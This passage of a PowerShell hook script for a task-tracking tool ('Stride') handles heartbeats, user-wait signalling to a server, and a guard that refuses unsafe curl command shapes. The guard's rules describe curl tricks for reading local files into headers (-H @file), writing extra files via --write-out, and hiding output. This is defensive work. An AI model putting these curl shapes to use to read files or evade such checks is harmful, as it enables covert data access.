function Invoke-StrideHeartbeat {
    param([string]$Activity = '')
    if (-not (Test-Path -LiteralPath $StrideMd -PathType Leaf)) { return }
    if (Test-StrideLiveReportingEnvOff) { return }
    $dir = Get-StrideDir
    $stamp = Join-Path $dir '.heartbeat-last'
    $sstamp = Join-Path $dir '.session-signal-last'
    $now = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    if (-not (Test-HeartbeatDue -Stamp $stamp -Now $now) -and -not (Test-HeartbeatDue -Stamp $sstamp -Now $now)) { return }
    $c = Read-HeartbeatCache
    # (W3261) The no-claim rule, as in the bash twin.
    $claimed = ($c.TaskId -match '^[0-9]{1,18}\z' -and $c.ClaimId -match '^[0-9]{1,18}\z')
    if ($claimed) {
        $pair = $c.TaskId + ':' + $c.ClaimId
        foreach ($f in @('.heartbeat-stopped', '.heartbeat-completed')) {
            $pf = Join-Path $dir $f
            if (Test-Path -LiteralPath $pf -PathType Leaf) {
                $seen = ''
                try { $seen = ([IO.File]::ReadAllText($pf) -split "`n")[0] } catch { }
                if ($seen -eq $pair) { $claimed = $false }
            }
        }
    }
    if ($claimed) {
        if (-not (Test-HeartbeatDue -Stamp $stamp -Now $now)) { return }
        if (Test-StrideLiveReportingFileOff) { return }
        $auth = Read-HeartbeatAuth
        if (-not $auth.Url -or -not $auth.Token) { return }
        # Stamp BEFORE sending, and send nothing when the stamp cannot be written.
        if (-not (Write-HeartbeatStamp -Stamp $stamp -Value $now)) { return }
        Start-HeartbeatChild -ChildArgs @('heartbeat-send', $c.TaskId, $c.ClaimId)
        return
    }
    # (W3261) No claim: the session signal, at most once a minute.
    if (-not (Test-HeartbeatDue -Stamp $sstamp -Now $now)) { return }
    if (Test-StrideLiveReportingFileOff) { return }
    $auth = Read-HeartbeatAuth
    if (-not $auth.Url -or -not $auth.Token) { return }
    $key = Get-StrideSessionKey
    if (-not $key) { return }
    $act = 'none'
    if ($Activity -ceq 'after_review' -or $Activity -ceq 'after_goal') { $act = $Activity }
    if (-not (Write-HeartbeatStamp -Stamp $sstamp -Value $now)) { return }
    Start-HeartbeatChild -ChildArgs @('session-signal-send', $key, $act)
}

# (W3189) PostToolUse runs `heartbeat-post`, the only phase that delivers a
# stop notice; PreToolUse runs `heartbeat`.
if ($Phase -eq 'heartbeat-post') {
    try { Invoke-HeartbeatNoticeDelivery } catch { }
    try { Invoke-StrideHeartbeat } catch { }
    exit 0
}
if ($Phase -eq 'heartbeat') {
    try { Invoke-StrideHeartbeat } catch { }
    # (W3405) A tool call of the main session ends the wait of a turn that had
    # ended. Only while there is one: go on to the waiting signal's dispatch.
    $turnOn = $false
    try { $turnOn = [IO.Directory]::GetFiles((Get-StrideDir), '.user-wait.*').Where({ $_.EndsWith('.turn', [StringComparison]::Ordinal) }).Count -gt 0 } catch { }
    if (-not $turnOn) { exit 0 }
}
# (W3274) PreToolUse and PostToolUse of the Agent tool only. Silent, exit 0,
# the post in a background child: it never blocks or fails the dispatch.
if ($Phase -eq 'agent-step') {
    try { Invoke-StrideAgentStep -Mode 'pre' | Out-Null } catch { }
    exit 0
}
if ($Phase -eq 'agent-step-post') {
    try { Invoke-StrideAgentStep -Mode 'post' | Out-Null } catch { }
    exit 0
}
if ($Phase -eq 'session-signal-send') {
    $ssKey = if ($args.Count -gt 1) { [string]$args[1] } else { '' }
    $ssAct = if ($args.Count -gt 2) { [string]$args[2] } else { '' }
    try { Send-StrideSessionSignal -Key $ssKey -Activity $ssAct } catch { }
    exit 0
}
if ($Phase -eq 'step-send') {
    $stTask = if ($args.Count -gt 1) { [string]$args[1] } else { '' }
    $stClaim = if ($args.Count -gt 2) { [string]$args[2] } else { '' }
    $stStep = if ($args.Count -gt 3) { [string]$args[3] } else { '' }
    $stState = if ($args.Count -gt 4) { [string]$args[4] } else { '' }
    $stDur = if ($args.Count -gt 5) { [string]$args[5] } else { '' }
    try { Send-StrideStepChild -TaskId $stTask -ClaimId $stClaim -Step $stStep -State $stState -Dur $stDur } catch { }
    exit 0
}
if ($Phase -eq 'heartbeat-send') {
    $hbTask = if ($args.Count -gt 1) { [string]$args[1] } else { '' }
    $hbClaim = if ($args.Count -gt 2) { [string]$args[2] } else { '' }
    try { Send-StrideHeartbeat -TaskId $hbTask -ClaimId $hbClaim } catch { }
    exit 0
}

# --- (W3378) The waiting signal ----------------------------------------------
# The bash twin's stride_user_wait_*, with the same files and the same bytes;
# the design is described there. `user-wait` runs on PermissionRequest and
# `user-wait-end` on the events that mean the asking agent went on. Each changes
# small files under .stride/ and starts a `user-wait-sync` child, which posts
# the difference between the open prompts and what the server was told, under a
# lock.
#
# Only the event name, whether the tool is AskUserQuestion, the agent id, the ids
# of the background tasks and whether anything runs or is scheduled leave the
# parser. Never prints: output here could answer the prompt.
#
# (W3405) `user-wait-stop` runs on Stop and also writes the turn's record, which
# counts as a question once it is 15 seconds old; see the bash twin.

# The first line of a plain file, or ''.
function Read-StrideUserWaitFile {
    param([string]$Path)
    try {
        $it = Get-Item -LiteralPath $Path -Force -ErrorAction Stop
        if ($it.PSIsContainer -or ($it.Attributes -band [IO.FileAttributes]::ReparsePoint)) { return '' }
        return ([IO.File]::ReadAllText($Path) -split "`n")[0].TrimEnd("`r")
    } catch { return '' }
}

# Writes one line through a temp file and a rename; $false when it cannot.
function Write-StrideUserWaitFile {
    param([string]$Path, [string]$Text)
    $tmp = $Path + '.' + [guid]::NewGuid().ToString('N')
    try {
        New-Item -ItemType Directory -Force -Path (Split-Path -Parent $Path) | Out-Null
        [IO.File]::WriteAllText($tmp, "$Text`n")
        Move-StrideStateFile -Tmp $tmp -Dest $Path
        return $true
    } catch {
        Remove-Item -Force -LiteralPath $tmp -ErrorAction SilentlyContinue
        return $false
    }
}

# How long a turn must have ended before it counts as a wait, in seconds.
# STRIDE_TURN_WAIT_SECS can only shorten it, for tests.
function Get-StrideTurnWaitSecs {
    if ([string]$env:STRIDE_TURN_WAIT_SECS -cmatch '^([1-9]|1[0-5])\z') { return [int]$env:STRIDE_TURN_WAIT_SECS }
    return 15
}

# True when the turn's record counts: it is old enough, and the gate has refused
# nothing since. The gate deletes its line when it permits, so no line is no
# refusal.
function Test-StrideTurnWaitCounts {
    param([string]$Dir, [string]$Path)
    $l = Read-StrideUserWaitFile -Path $Path
    if ($l -cnotmatch '^([1-9][0-9]{0,11}) (.*)\z') { return $false }
    $at = [long]$Matches[1]
    $was = [string]$Matches[2]
    if (([DateTimeOffset]::UtcNow.ToUnixTimeSeconds() - $at) -lt (Get-StrideTurnWaitSecs)) { return $false }
    $gate = Read-StrideUserWaitFile -Path (Join-Path $Dir '.stop-gate-blocks')
    return ((-not $gate) -or ($gate -ceq $was))
}

# The agents (main, sub-<id> or turn) with a record under -Prefix. A name with a
# dot after the prefix is a temp file still being written.
function Get-StrideUserWaitAgents {
    param([string]$Dir, [string]$Prefix)
    if (-not (Test-Path -LiteralPath $Dir -PathType Container)) { return }
    foreach ($f in [IO.Directory]::GetFiles($Dir, $Prefix + '*')) {
        $n = [IO.Path]::GetFileName($f)
        if (-not $n.StartsWith($Prefix, [StringComparison]::Ordinal)) { continue }
        $a = $n.Substring($Prefix.Length)
        if ($a -ceq 'main' -or $a -ceq 'turn' -or $a -cmatch '^sub-[A-Za-z0-9_-]{1,64}\z') { $a }
    }
}

# question when any open prompt is one, else permission, or '' with none open.
function Get-StrideUserWaitKind {
    param([string]$Dir, [string]$Prefix)
    $want = ''
    foreach ($a in @(Get-StrideUserWaitAgents -Dir $Dir -Prefix $Prefix)) {
        if ($a -ceq 'turn') {
            if (Test-StrideTurnWaitCounts -Dir $Dir -Path (Join-Path $Dir ($Prefix + $a))) { return 'question' }
            continue
        }
        $k = Read-StrideUserWaitFile -Path (Join-Path $Dir ($Prefix + $a))
        if ($k -ceq 'question') { return 'question' }
        if ($k -ceq 'permission') { $want = 'permission' }
    }
    return $want
}

function Remove-StrideUserWaitRecords {
    param([string]$Dir, [string]$Prefix)
    if (-not (Test-Path -LiteralPath $Dir -PathType Container)) { return }
    foreach ($f in [IO.Directory]::GetFiles($Dir, $Prefix + '*')) {
        if (([IO.Path]::GetFileName($f)).StartsWith($Prefix, [StringComparison]::Ordinal)) {
            Remove-Item -Force -LiteralPath $f -ErrorAction SilentlyContinue
        }
    }
}

# Takes the lock file, waiting up to 30 seconds. A holder makes one post of at
# most 2 seconds, so an owner unchanged for 5 is dead.
function Lock-StrideUserWait {
    param([string]$Path, [string]$Me)
    $prev = ''
    $same = 0
    for ($i = 0; $i -lt 150; $i++) {
        Remove-StrideLink -Path $Path
        try {
            $fs = [IO.File]::Open($Path, [IO.FileMode]::CreateNew, [IO.FileAccess]::Write)
            try {
                $b = [Text.Encoding]::ASCII.GetBytes("$Me`n")
                $fs.Write($b, 0, $b.Length)
            } finally { $fs.Dispose() }
            return $true
        } catch { }
        $seen = Read-StrideUserWaitFile -Path $Path
        if ($seen -ceq $prev) { $same++ } else { $prev = $seen; $same = 0 }
        if ($same -ge 25) {
            try { [IO.File]::Delete($Path) } catch { return $false }
            $same = 0
        }
        Start-Sleep -Milliseconds 200
    }
    return $false
}

# The `user-wait-sync` child: posts what the server has not been told yet.
function Sync-StrideUserWait {
    param([string]$TaskId, [string]$ClaimId, [string]$Delay = '0')
    if ($TaskId -notmatch '^[0-9]{1,18}\z' -or $ClaimId -notmatch '^[0-9]{1,18}\z') { return }
    $dir = Get-StrideDir
    $pair = $TaskId + '.' + $ClaimId
    $prefix = '.user-wait.' + $pair + '.'
    $on = Join-Path $dir ('.user-wait-on.' + $pair)
    $lock = Join-Path $dir ('.user-wait-lock.' + $pair)
    $refused = Join-Path $dir ('.user-wait-refused.' + $pair)
    # A little over: a turn's record is dated in whole seconds.
    if ($Delay -cmatch '^([1-9]|1[0-5])\z') { Start-Sleep -Milliseconds (1000 * [int]$Delay + 100) }
    $me = [string]$PID + '.' + [guid]::NewGuid().ToString('N')
    if (-not (Lock-StrideUserWait -Path $lock -Me $me)) { return }
    try {
        $want = Get-StrideUserWaitKind -Dir $dir -Prefix $prefix
        $was = Read-StrideUserWaitFile -Path $on
        if ($want -cne $was -and -not (Test-Path -LiteralPath $refused)) {
            $ev = '{"step":"user_wait","state":"finished"}'
            if ($want) { $ev = '{"step":"user_wait","state":"started","kind":"' + $want + '"}' }
            # A start is noted before it goes out: one that got no answer may
            # still have arrived, so its end must be sent too.
            if (-not $want -or (Write-StrideUserWaitFile -Path $on -Text $want)) {
                $script:StrideLastPostCode = ''
                Invoke-StrideStepPost -Want $TaskId -Step 'user_wait' -Events $ev -Mode 'fg' -WantClaim $ClaimId -Mark '-'
                $code = $script:StrideLastPostCode
                if ($code -ceq '404' -or $code -ceq '422') {
                    # A server that does not know the signal. The heartbeats go on.
                    [void](Write-StrideUserWaitFile -Path $refused -Text '1')
                    Remove-StrideUserWaitRecords -Dir $dir -Prefix $prefix
                    Remove-Item -Force -LiteralPath $on -ErrorAction SilentlyContinue
                } elseif (-not $want -and $code -cmatch '^[0-9]{3}\z' -and $code -cnotmatch '^(000|429|5[0-9][0-9])\z') {
                    # With no answer an end is tried again at the next ending event.
                    Remove-Item -Force -LiteralPath $on -ErrorAction SilentlyContinue
                }
            }
        }
    } finally {
        if ((Read-StrideUserWaitFile -Path $lock) -ceq $me) { Remove-Item -Force -LiteralPath $lock -ErrorAction SilentlyContinue }
    }
}

# @{ Event; Kind; Agent; Ids; Idle } from hook input text. Agent is '' for an
# agent_id outside its charset; Ids is $null when there is no background_tasks
# list. Idle is $true when that list is there, none of its tasks runs (one with
# no status counts as running) and no prompt is scheduled.
function Read-StrideUserWaitInput {
    param([string]$Text)
    $r = @{ Event = ''; Kind = 'permission'; Agent = 'main'; Ids = $null; Idle = $false }
    $busy = $false
    $crons = $false
    $ev = $null
    $tool = $null
    $agent = $null
    $ids = $null
    $idRe = '^[A-Za-z0-9_-]{1,64}\z'
    if ('System.Text.Json.JsonDocument' -as [type]) {
        $kinds = [System.Text.Json.JsonValueKind]
        $doc = [System.Text.Json.JsonDocument]::Parse($Text)
        try {
            $root = $doc.RootElement
            if ($root.ValueKind -ne $kinds::Object) { return $r }
            foreach ($p in $root.EnumerateObject()) {
                if ($p.Name -ceq 'hook_event_name') {
                    $ev = if ($p.Value.ValueKind -eq $kinds::String) { $p.Value.GetString() } else { $null }
                } elseif ($p.Name -ceq 'tool_name') {
                    $tool = if ($p.Value.ValueKind -eq $kinds::String) { $p.Value.GetString() } else { $null }
                } elseif ($p.Name -ceq 'agent_id') {
                    # Anything but a string or null is an id that cannot be used.
                    $agent = if ($p.Value.ValueKind -eq $kinds::String) { $p.Value.GetString() } elseif ($p.Value.ValueKind -eq $kinds::Null) { $null } else { '' }
                } elseif ($p.Name -ceq 'background_tasks') {
                    $ids = $null
                    $busy = $false
                    if ($p.Value.ValueKind -eq $kinds::Array) {
                        $ids = New-Object System.Collections.ArrayList
                        foreach ($t in $p.Value.EnumerateArray()) {
                            if ($t.ValueKind -ne $kinds::Object) { $busy = $true; continue }
                            $st = 'running'
                            foreach ($q in $t.EnumerateObject()) {
                                if ($q.Name -ceq 'id' -and $q.Value.ValueKind -eq $kinds::String) { [void]$ids.Add($q.Value.GetString()) }
                                if ($q.Name -ceq 'status') { $st = if ($q.Value.ValueKind -eq $kinds::String) { $q.Value.GetString() } else { 'running' } }
                            }
                            if ($st -ceq 'running') { $busy = $true }
                        }
                    }
                } elseif ($p.Name -ceq 'session_crons') {
                    $crons = -not ($p.Value.ValueKind -eq $kinds::Null -or ($p.Value.ValueKind -eq $kinds::Array -and $p.Value.GetArrayLength() -eq 0))
                }
            }
        } finally { $doc.Dispose() }
    } else {
        $obj = $Text | ConvertFrom-Json
        if ($obj -isnot [System.Management.Automation.PSCustomObject]) { return $r }
        foreach ($p in $obj.PSObject.Properties) {
            if ($p.Name -ceq 'hook_event_name') { $ev = $p.Value }
            elseif ($p.Name -ceq 'tool_name') { $tool = $p.Value }
            elseif ($p.Name -ceq 'session_crons') { $crons = -not ($null -eq $p.Value -or ($p.Value -is [array] -and $p.Value.Count -eq 0)) }
            elseif ($p.Name -ceq 'agent_id') { $agent = if ($null -eq $p.Value -or $p.Value -is [string]) { $p.Value } else { '' } }
            elseif ($p.Name -ceq 'background_tasks' -and $p.Value -is [array]) {
                $ids = New-Object System.Collections.ArrayList
                foreach ($t in $p.Value) {
                    if ($t -isnot [System.Management.Automation.PSCustomObject]) { $busy = $true; continue }
                    $st = 'running'
                    foreach ($q in $t.PSObject.Properties) {
                        if ($q.Name -ceq 'id' -and $q.Value -is [string]) { [void]$ids.Add($q.Value) }
                        if ($q.Name -ceq 'status') { $st = if ($q.Value -is [string]) { $q.Value } else { 'running' } }
                    }
                    if ($st -ceq 'running') { $busy = $true }
                }
            }
        }
    }
    if ($ev -is [string] -and $ev -cmatch '^[A-Za-z]{1,32}\z') { $r.Event = $ev }
    if ($tool -is [string] -and $tool -ceq 'AskUserQuestion') { $r.Kind = 'question' }
    if ($null -ne $agent) { $r.Agent = if ($agent -cmatch $idRe) { 'sub-' + $agent } else { '' } }
    $r.Ids = $ids
    $r.Idle = ($null -ne $ids -and -not $busy -and -not $crons)
    return $r
}

function Start-StrideUserWaitSync {
    param([string]$TaskId, [string]$ClaimId, [string]$Delay)
    # Output files of its own, so parallel workers never share them. Those of
    # earlier workers go first; Windows keeps the ones still in use.
    Remove-StrideUserWaitRecords -Dir (Get-StrideDir) -Prefix '.user-wait-child.'
    Start-HeartbeatChild -ChildArgs @('user-wait-sync', $TaskId, $ClaimId, $Delay) `
        -Name ('user-wait-child.' + [guid]::NewGuid().ToString('N'))
}

# -Mode start, end, stop (an end that can also start a turn's wait) or resume (a
# tool call, which ends a turn's wait and nothing else). Never throws past the
# dispatch.
function Invoke-StrideUserWait {
    param([string]$Mode)
    $dir = Get-StrideDir
    $gate = ''
    $at = 0
    if ($Mode -ceq 'stop') {
        # First of all: the gate runs beside this hook and may refuse at any moment.
        $gate = Read-StrideUserWaitFile -Path (Join-Path $dir '.stop-gate-blocks')
        $at = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
    }
    if ($Mode -ceq 'end') {
        # Nothing open, the usual case: leave before the input or the cache is read.
        if (-not (Test-Path -LiteralPath $dir -PathType Container)) { return }
        $open = @([IO.Directory]::GetFiles($dir, '.user-wait*') | Where-Object {
                ([IO.Path]::GetFileName($_)) -cmatch '^\.user-wait(-on)?\.' })
        if ($open.Count -eq 0) { return }
    }
    $c = Get-StrideStepPair
    if ($null -eq $c) {
        # The claim ended or reporting is off: forget the wait, send nothing.
        if ($Mode -cne 'start') {
            Remove-StrideUserWaitRecords -Dir $dir -Prefix '.user-wait.'
            Remove-StrideUserWaitRecords -Dir $dir -Prefix '.user-wait-on.'
        }
        return
    }
    $pair = $c.TaskId + '.' + $c.ClaimId
    $prefix = '.user-wait.' + $pair + '.'
    $on = Join-Path $dir ('.user-wait-on.' + $pair)
    if ($Mode -ceq 'start' -and (Test-Path -LiteralPath (Join-Path $dir ('.user-wait-refused.' + $pair)))) { return }
    if (-not [Console]::IsInputRedirected) { return }
    $in = $null
    try {
        $reader = New-Object System.IO.StreamReader([Console]::OpenStandardInput(), (New-Object System.Text.UTF8Encoding($false)))
        $in = Read-StrideUserWaitInput -Text ($reader.ReadToEnd())
    } catch { return }
    if (-not $in.Agent) { return }
    $mine = Join-Path $dir ($prefix + $in.Agent)
    if ($Mode -ceq 'start') {
        if ($in.Event -cne 'PermissionRequest') { return }
        if (-not (Write-StrideUserWaitFile -Path $mine -Text $in.Kind)) { return }
        # A second later, so a prompt that another hook answers at once is not shown.
        Start-StrideUserWaitSync -TaskId $c.TaskId -ClaimId $c.ClaimId -Delay '1'
        return
    }
    $turn = Join-Path $dir ($prefix + 'turn')
    if ($Mode -ceq 'resume') {
        if ($in.Event -cne 'PreToolUse' -or $in.Agent -cne 'main') { return }
        Remove-Item -Force -LiteralPath $turn -ErrorAction SilentlyContinue
        Start-StrideUserWaitSync -TaskId $c.TaskId -ClaimId $c.ClaimId -Delay '0'
        return
    }
    $gone = $false
    if ($in.Agent -ceq 'main' -and @('PostToolBatch', 'Interrupt', 'UserPromptSubmit') -ccontains $in.Event -and (Test-Path -LiteralPath $turn)) {
        Remove-Item -Force -LiteralPath $turn -ErrorAction SilentlyContinue
        $gone = $true
    }
    if ($in.Event -ceq 'SessionEnd') {
        $gone = @(Get-StrideUserWaitAgents -Dir $dir -Prefix $prefix).Count -gt 0
        Remove-StrideUserWaitRecords -Dir $dir -Prefix $prefix
    } elseif ($in.Event -ceq 'SubagentStop' -and $in.Agent -ceq 'main') {
        return
    } elseif (@('PostToolBatch', 'SubagentStop', 'Interrupt', 'UserPromptSubmit', 'Stop') -ccontains $in.Event) {
        if (Test-Path -LiteralPath $mine) {
            Remove-Item -Force -LiteralPath $mine -ErrorAction SilentlyContinue
            $gone = $true
        }
    } else { return }
    # A subagent stopped while it waited sends nothing of its own, but the main
    # session's next Stop no longer lists it.
    if ($in.Event -ceq 'Stop' -and $in.Agent -ceq 'main' -and $null -ne $in.Ids) {
        foreach ($a in @(Get-StrideUserWaitAgents -Dir $dir -Prefix $prefix)) {
            if (-not $a.StartsWith('sub-', [StringComparison]::Ordinal) -or $in.Ids.Contains($a.Substring(4))) { continue }
            Remove-Item -Force -LiteralPath (Join-Path $dir ($prefix + $a)) -ErrorAction SilentlyContinue
            $gone = $true
        }
    }
    if ($Mode -ceq 'stop' -and $in.Event -ceq 'Stop' -and $in.Agent -ceq 'main') {
        if (-not $in.Idle -or (Test-Path -LiteralPath (Join-Path $dir ('.user-wait-refused.' + $pair)))) {
            if (Test-Path -LiteralPath $turn) {
                Remove-Item -Force -LiteralPath $turn -ErrorAction SilentlyContinue
                $gone = $true
            }
        } elseif (-not (Test-StrideTurnWaitCounts -Dir $dir -Path $turn)) {
            # One that counts already is the same wait: it keeps its start.
            if (Write-StrideUserWaitFile -Path $turn -Text "$at $gate") {
                Start-StrideUserWaitSync -TaskId $c.TaskId -ClaimId $c.ClaimId -Delay ([string](Get-StrideTurnWaitSecs))
            }
        }
    }
    # A record went away, or an earlier end got no answer.
    if ($gone -or ((Test-Path -LiteralPath $on) -and -not (Get-StrideUserWaitKind -Dir $dir -Prefix $prefix))) {
        Start-StrideUserWaitSync -TaskId $c.TaskId -ClaimId $c.ClaimId -Delay '0'
    }
}

if ($Phase -eq 'user-wait') {
    try { Invoke-StrideUserWait -Mode 'start' | Out-Null } catch { }
    exit 0
}
if ($Phase -eq 'user-wait-end') {
    try { Invoke-StrideUserWait -Mode 'end' | Out-Null } catch { }
    exit 0
}
if ($Phase -eq 'user-wait-stop') {
    try { Invoke-StrideUserWait -Mode 'stop' | Out-Null } catch { }
    exit 0
}
# (W3405) The heartbeat dispatch above comes here only when a turn's wait is on.
if ($Phase -eq 'heartbeat') {
    try { Invoke-StrideUserWait -Mode 'resume' | Out-Null } catch { }
    exit 0
}
if ($Phase -eq 'user-wait-sync') {
    $uwTask = if ($args.Count -gt 1) { [string]$args[1] } else { '' }
    $uwClaim = if ($args.Count -gt 2) { [string]$args[2] } else { '' }
    $uwDelay = if ($args.Count -gt 3) { [string]$args[3] } else { '0' }
    try { Sync-StrideUserWait -TaskId $uwTask -ClaimId $uwClaim -Delay $uwDelay | Out-Null } catch { }
    exit 0
}

# Exit early if no phase argument
if (-not $Phase) { exit 0 }

if (-not (Test-Path $StrideMd)) { exit 0 }

# Read Claude Code hook input from stdin.
#
# W2131 note on ordering: the unsafe-curl guard below sits AFTER this
# .stride.md gate. An earlier revision hoisted the read above it so the guard
# would fire in projects with no .stride.md, on the reasoning that such a
# project "still loses its diff silently". That reasoning was wrong -- every
# capture path sits below this gate, so such a project captures nothing and has
# no diff to lose -- and the hoist widened the guard's blast radius to every
# project on the machine. Mirrors the same revert in stride-hook.sh.
#
# Read it as UTF-8 (Claude Code writes UTF-8 JSON). The automatic $input
# decodes with the console code page, which on Windows PowerShell 5.1 is the
# OEM one, and turned a non-ASCII attachment filename into mojibake and a
# different local name than the bash half's (D403). $input must not appear at
# this script's top level at all: a reference to it makes the host drain stdin
# before the first line runs -- and PowerShell names are case-insensitive, so
# a variable spelled with a capital I IS that automatic variable. Lines are re-joined
# with LF exactly as @($input) -join "`n" did; a console (not redirected)
# stdin reads as empty, as $input did.
$RawInput = ''
if ([Console]::IsInputRedirected) {
    try {
        $stdinReader = New-Object System.IO.StreamReader([Console]::OpenStandardInput(), (New-Object System.Text.UTF8Encoding($false)))
        $stdinLines = [regex]::Split($stdinReader.ReadToEnd(), "\r\n|\r|\n")
        $stdinCount = $stdinLines.Count
        if ($stdinCount -gt 0 -and $stdinLines[$stdinCount - 1] -eq '') { $stdinCount-- }
        if ($stdinCount -gt 0) { $RawInput = $stdinLines[0..($stdinCount - 1)] -join "`n" }
    } catch { $RawInput = '' }
}
if (-not $RawInput) { exit 0 }

# --- Extract the Bash command from hook JSON ---
$Command = ''
try {
    $json = $RawInput | ConvertFrom-Json
    $Command = $json.tool_input.command
} catch {
    # Fallback: simple string extraction for "command" : "value"
    if ($RawInput -match '"command"\s*:\s*"([^"]*)"') {
        $Command = $Matches[1]
    }
}

if (-not $Command) { exit 0 }

# (W3261) Leave the session key for the heartbeat path, which never reads stdin.
try { Write-StrideSessionKey -InputJson $RawInput } catch { }

# --- W2131: refuse unsafe Stride API curl shapes (PreToolUse) --------------
#
# Mirror of the guard in stride-hook.sh. W2174 added a third rule there refusing
# shell stdout redirection; W2175 determined that this half already carried the
# other two -- the guard was never absent here, only one rule short -- and added
# the third. The two halves now enforce the same three code-enforced rules and
# return the same four refusal kinds. The four curl invocation rules are stated
# in stride-claiming-tasks, stride-workflow and stride-completing-tasks.
# They were still broken under load, and the failure is SILENT: the hook reads
# the API response off stdout to capture the diff and refresh the env cache, so
# hiding stdout means the diff is never captured and the task shows an empty
# changed_files with no error at all.
#
# The command text carries a Bearer token. Nothing below inspects, stores or
# emits any part of it -- matching is on URL and flag/pipe shape only, and the
# refusal message is a static string that never interpolates the command.

# tee is deliberately absent: it is the one blessed pipe, because it passes
# stdout through unchanged.
$StrideGuardTransformers = @('jq', 'head', 'awk', 'grep', 'sed')

# Resolve the effective command word of a pipeline stage: step over an
# env/command wrapper and any VAR=VALUE assignments, then basename it, so
# `env FOO=1 /usr/bin/jq` and `jq` resolve alike. Mirrors
# stride_guard_cmd_word in stride-hook.sh.
function Get-StrideGuardCmdWord {
    param([string]$Segment)
    $words = @($Segment.Trim() -split '\s+' | Where-Object { $_ -ne '' })
    $i = 0
    while ($i -lt $words.Count) {
        $w = $words[$i]
        if ($w -ceq 'env' -or $w -ceq 'command') { $i++; continue }
        if ($w -cmatch '^[^=\s]+=') { $i++; continue }
        break
    }
    if ($i -ge $words.Count) { return '' }
    return ($words[$i] -replace '^.*/', '')
}

# (D403) A -H/--header value that curl would read from a file (@...) or that
# the shell could expand into one ($...). Compared on the first CHARACTER,
# ordinally: the culture-sensitive String.StartsWith treats '@' followed by a
# combining mark as a different grapheme and says no.
function Test-StrideHeaderValueRefused {
    param([string]$Value)
    if ([string]::IsNullOrEmpty($Value)) { return $false }
    return ($Value[0] -eq [char]'@' -or $Value[0] -eq [char]'$')
}

# (W2522) The ONE exemption from the -o/--output refusal -- the twin of
# stride-hook.sh's stride_guard_attachment_exempt, rule for rule; read that
# comment for why each rule exists. A GET of /api/tasks/<id>/attachments/<id>,
# one simple curl and nothing else (no operator, substitution, unquoted glob or
# $, double-quoted $ other than a plain $NAME or ${NAME}, or empty word),
# every option on the allowlist, exactly one -o/--output, whose target is an
# absolute literal path under this project's .stride/attachments/<dir>/<file>
# (never manifest.json in any case, never a link, and only once the claim
# hook's .gitignore exists). No -w/--write-out and no -H @file (D403).
# Returns $true only for an exempt command.
function Test-StrideAttachmentCurlExempt {
    param([string]$Cmd)
    if ($Cmd.Length -gt 4000) { return $false }
    # Quote-aware tokeniser. Any operator, substitution, backtick, newline,
    # unquoted glob or brace character, or unterminated quote means a shape
    # this exemption never admits.
    $words = New-Object System.Collections.ArrayList
    $w = New-Object System.Text.StringBuilder
    $have = $false
    $q = ''
    $n = $Cmd.Length
    for ($i = 0; $i -lt $n; $i++) {
        $c = $Cmd[$i]
        if ($c -eq [char]"`n" -or $c -eq [char]"`r" -or $c -eq [char]'`') { return $false }
        if ($q -eq 's') {
            if ($c -eq [char]"'") { $q = '' } else { [void]$w.Append($c) }
            continue
        }
        if ($q -eq 'd') {
            if ($c -eq [char]'"') { $q = ''; continue }
            if ($c -eq [char]'\' -and ($i + 1) -lt $n) {
                $d = $Cmd[$i + 1]
                if ($d -eq [char]'"' -or $d -eq [char]'\' -or $d -eq [char]'$') { [void]$w.Append($d); $i++; continue }
            }
            # Inside double quotes only a plain $NAME or ${NAME} is one word
            # for certain; "$@", "${a[@]}", "$*" and the rest are refused.
            if ($c -eq [char]'$' -and -not ([regex]'\G(?:[A-Za-z_]|\{[A-Za-z_][A-Za-z0-9_]*\})').Match($Cmd, $i + 1).Success) { return $false }
            [void]$w.Append($c)
            continue
        }
        if ($c -eq [char]' ' -or $c -eq [char]"`t") {
            # An empty word ('' or "") is refused, as in the bash twin.
            if ($have -and $w.Length -eq 0) { return $false }
            if ($have) { [void]$words.Add($w.ToString()); [void]$w.Clear(); $have = $false }
            continue
        }
        $have = $true
        if ($c -eq [char]"'") { $q = 's'; continue }
        if ($c -eq [char]'"') { $q = 'd'; continue }
        if ($c -eq [char]'\') {
            if (($i + 1) -lt $n) { [void]$w.Append($Cmd[$i + 1]); $i++ }
            continue
        }
        # An unquoted $ is refused: the shell would split its expansion into
        # words this function never sees. A variable base must be quoted.
        if ('|&;<>()*?[]{}~$'.IndexOf($c) -ge 0) { return $false }
        [void]$w.Append($c)
    }
    if ($q -ne '') { return $false }
    if ($have -and $w.Length -eq 0) { return $false }
    if ($have) { [void]$words.Add($w.ToString()) }
    if ($words.Count -lt 1 -or $words[0] -cne 'curl') { return $false }

    $outs = 0; $api = 0; $pos = 0; $urlOk = $false; $target = ''; $expect = ''
    $urlRe = '\A(https?://[A-Za-z0-9.-]+(:[0-9]{1,5})?|\$[A-Za-z_][A-Za-z0-9_]*|\$\{[A-Za-z_][A-Za-z0-9_]*\})/api/tasks/[0-9]{1,20}/attachments/[0-9]{1,20}\z'
    $flagLong = @('--silent', '--show-error', '--fail', '--fail-with-body', '--globoff',
        '--no-progress-meter', '--compressed', '--create-dirs')
    # No --write-out/-w: its %output{} directive writes a second file
    # anywhere. No @file header value: curl would read headers from a file
    # (D403; the bash twin's rule).
    $valueLong = @('--user-agent', '--max-time', '--connect-timeout',
        '--retry', '--max-filesize', '--proto')
    for ($k = 1; $k -lt $words.Count; $k++) {
        $word = [string]$words[$k]
        if ($word -clike '*/api/*') { $api++ }
        if ($expect) {
            if ($expect -eq 'output') { $target = $word }
            elseif ($expect -eq 'method' -and $word -cne 'GET') { return $false }
            # A header value led by @ reads a file; one led by $ could expand to @.
            # Ordinal, never the culture-sensitive default: under ICU '@' and a
            # combining mark is one grapheme, so StartsWith('@') says no while
            # curl, reading the first byte, still opens the file.
            elseif ($expect -eq 'header' -and (Test-StrideHeaderValueRefused $word)) { return $false }
            $expect = ''
            continue
        }
        $eq = $word.IndexOf('=')
        $longName = if ($eq -gt 0) { $word.Substring(0, $eq) } else { $word }
        if ($word -ceq '--output') { $outs++; $expect = 'output' }
        elseif ($word -clike '--output=*') { $outs++; $target = $word.Substring(9) }
        elseif ($word -ceq '--request') { $expect = 'method' }
        elseif ($word -clike '--request=*') { if ($word.Substring(10) -cne 'GET') { return $false } }
        elseif ($word -ceq '--header') { $expect = 'header' }
        elseif ($word -clike '--header=*') { if (Test-StrideHeaderValueRefused $word.Substring(9)) { return $false } }
